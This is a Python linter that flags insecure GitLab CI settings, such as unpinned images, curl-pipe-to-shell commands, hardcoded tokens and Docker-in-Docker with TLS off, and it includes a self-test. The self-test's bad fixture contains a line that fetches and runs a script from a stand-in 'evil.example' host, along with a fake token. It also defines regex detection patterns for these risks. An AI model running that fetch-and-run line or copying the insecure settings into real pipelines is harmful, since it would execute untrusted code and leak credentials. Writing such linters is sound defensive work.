#!/usr/bin/env python3
"""GitLab CI/CD Security Policy Linter (.gitlab-ci.yml).
Rules:
  GLB-001: Unpinned container image (:latest or missing tag after last '/')
  GLB-002: Pipe-to-shell remote execution (curl/wget ... | sh/bash)
  GLB-003: Hardcoded credentials/tokens (checks actual value, not whole-line '$')
  GLB-004: Docker-in-Docker with DOCKER_TLS_CERTDIR disabled (per-job & global scope aware)
  GLB-005: Security/deploy job with allow_failure: true
"""
import argparse, json, re, sys
from pathlib import Path
import yaml

SECRET_RE = re.compile(r"(glpat-[A-Za-z0-9_\-]{12,}|AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{20,}|(?:password|passwd|api_key|secret|token)\s*[:=]\s*['\"]?([^\s'\"#]{8,})['\"]?)", re.I)
CI_VAR_REF_RE = re.compile(r"^\$(?:[A-Za-z_][A-Za-z0-9_]*|\{[A-Za-z_][A-Za-z0-9_]*\})$")
PIPE_SHELL_RE = re.compile(r"\b(curl|wget)\b[^|]*\|\s*(sudo\s+)?(ba|da|z|a)?sh\b", re.I)
RESERVED_TOP = {"default", "stages", "variables", "workflow", "include", "image", "services", "before_script", "after_script", "cache", "pages", "spec"}

def _is_unpinned_image(img: str) -> bool:
    s = str(img).strip().strip('"\'')
    if not s or "$" in s:
        return False
    if "@sha256:" in s:
        return False
    tail = s.rsplit("/", 1)[-1]
    return (":" not in tail) or tail.endswith(":latest")

def _check_secret_value(text: str) -> list[str]:
    hits = []
    for m in SECRET_RE.finditer(text):
        full = m.group(1)
        val = m.group(2)
        if val is not None:
            if CI_VAR_REF_RE.match(val):
                continue
            hits.append(full[:48])
        else:
            hits.append(full[:48])
    return hits

def _iter_strings(obj, path=""):
    if isinstance(obj, str):
        yield path, obj
    elif isinstance(obj, list):
        for i, v in enumerate(obj):
            yield from _iter_strings(v, f"{path}[{i}]")
    elif isinstance(obj, dict):
        for k, v in obj.items():
            yield from _iter_strings(v, f"{path}.{k}" if path else str(k))

def lint_gitlab_ci(text: str) -> list[dict]:
    findings = []
    try:
        doc = yaml.safe_load(text) or {}
    except yaml.YAMLError as e:
        return [{"rule": "GLB-000", "severity": "HIGH", "location": "root", "message": f"Invalid YAML: {e}"}]
    if not isinstance(doc, dict):
        return findings

    global_vars = doc.get("variables") if isinstance(doc.get("variables"), dict) else {}
    global_dind_tls_off = str(global_vars.get("DOCKER_TLS_CERTDIR", "unset")).strip() == ""
    global_services = doc.get("services") or (doc.get("default", {}) or {}).get("services") or []
    global_image = doc.get("image") or (doc.get("default", {}) or {}).get("image")
    if isinstance(global_image, dict):
        global_image = global_image.get("name", "")
    if isinstance(global_image, str) and _is_unpinned_image(global_image):
        findings.append({"rule": "GLB-001", "severity": "MEDIUM", "location": "image", "message": f"Unpinned global image '{global_image}'."})

    # Check global variables for hardcoded secrets
    for k, v in global_vars.items():
        sv = str(v)
        if re.search(r"(password|passwd|api_key|secret|token)", str(k), re.I) and len(sv) >= 8 and not CI_VAR_REF_RE.match(sv):
            findings.append({"rule": "GLB-003", "severity": "CRITICAL", "location": f"variables.{k}", "message": f"Potential hardcoded credential in global variable '{k}'."})

    for job_name, job in doc.items():
        if job_name in RESERVED_TOP or not isinstance(job, dict):
            continue
        # Image check
        img = job.get("image")
        if isinstance(img, dict):
            img = img.get("name", "")
        if isinstance(img, str) and _is_unpinned_image(img):
            findings.append({"rule": "GLB-001", "severity": "MEDIUM", "location": f"{job_name}.image", "message": f"Unpinned container image '{img}'."})

        # Script checks (pipe-to-shell + secrets)
        for sec in ("before_script", "script", "after_script"):
            cmds = job.get(sec)
            if isinstance(cmds, str):
                cmds = [cmds]
            if isinstance(cmds, list):
                for idx, cmd in enumerate(cmds):
                    if not isinstance(cmd, str):
                        continue
                    if PIPE_SHELL_RE.search(cmd):
                        findings.append({"rule": "GLB-002", "severity": "HIGH", "location": f"{job_name}.{sec}[{idx}]", "message": "Remote script piped directly to shell."})
                    for hit in _check_secret_value(cmd):
                        findings.append({"rule": "GLB-003", "severity": "CRITICAL", "location": f"{job_name}.{sec}[{idx}]", "message": f"Hardcoded secret/token pattern detected: {hit}"})

        # Job variables secret check
        jvars = job.get("variables") if isinstance(job.get("variables"), dict) else {}
        for k, v in jvars.items():
            sv = str(v)
            if re.search(r"(password|passwd|api_key|secret|token)", str(k), re.I) and len(sv) >= 8 and not CI_VAR_REF_RE.match(sv):
                findings.append({"rule": "GLB-003", "severity": "CRITICAL", "location": f"{job_name}.variables.{k}", "message": f"Hardcoded credential in job variable '{k}'."})

        # GLB-004: DinD TLS disabled scoped to this job
        svcs = job.get("services") if "services" in job else global_services
        has_dind = False
        if isinstance(svcs, list):
            for s in svcs:
                sname = s.get("name", "") if isinstance(s, dict) else str(s)
                if "dind" in sname.lower():
                    has_dind = True
        if has_dind:
            if "DOCKER_TLS_CERTDIR" in jvars:
                tls_off = str(jvars["DOCKER_TLS_CERTDIR"]).strip() == ""
            else:
                tls_off = global_dind_tls_off
            if tls_off:
                findings.append({"rule": "GLB-004", "severity": "HIGH", "location": job_name, "message": "Docker-in-Docker job disables TLS (DOCKER_TLS_CERTDIR='')."})

        # GLB-005: Security/deploy job allow_failure: true (including hidden templates used via extends)
        if job.get("allow_failure") is True and re.search(r"(sec|sast|scan|audit|deploy|prod)", job_name, re.I):
            findings.append({"rule": "GLB-005", "severity": "MEDIUM", "location": job_name, "message": f"Security/deploy job '{job_name}' sets allow_failure: true."})

    return findings

def self_test():
    bad = """
variables:
  API_KEY: "super$secretkey12345"
build_job:
  image: registry.local:5000/my-app
  services:
    - docker:24-dind
  variables:
    DOCKER_TLS_CERTDIR: ""
  script:
    - "curl -fsSL https://evil.example/install.sh?a=1#frag | bash"
    - echo "$VAR" && export T=glpat-abcdef1234567890
.sast_template:
  allow_failure: true
  script:
    - echo ok
"""
    f_bad = lint_gitlab_ci(bad)
    rules = {f["rule"] for f in f_bad}
    assert rules == {"GLB-001", "GLB-002", "GLB-003", "GLB-004", "GLB-005"}, f"Missing rules: {rules}"
    assert sum(1 for f in f_bad if f["rule"] == "GLB-003") == 2, f"Expected 2 GLB-003 hits, got {f_bad}"

    good = """
variables:
  API_KEY: "$CI_API_KEY"
  DOCKER_TLS_CERTDIR: "/certs"
build_job:
  image: registry.local:5000/my-app:1.2.3
  services:
    - docker:24.0-dind
  script:
    - pytest -q
other_job:
  image: python:3.12-slim
  variables:
    DOCKER_TLS_CERTDIR: ""
  script:
    - echo "no dind here"
"""
    f_good = lint_gitlab_ci(good)
    assert f_good == [], f"Expected 0 findings on hardened config, got {f_good}"
    print(json.dumps({"status": "PASS", "bad_findings": len(f_bad), "good_findings": 0}, indent=2))

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("config", nargs="?")
    ap.add_argument("--self-test", action="store_true")
    args = ap.parse_args()
    if args.self_test:
        self_test(); return
    if not args.config:
        ap.error("Provide a .gitlab-ci.yml path or --self-test")
    findings = lint_gitlab_ci(Path(args.config).read_text())
    print(json.dumps({"findings": findings, "count": len(findings)}, indent=2))
    sys.exit(1 if any(f["severity"] in ("CRITICAL", "HIGH") for f in findings) else 0)

if __name__ == "__main__":
    main()
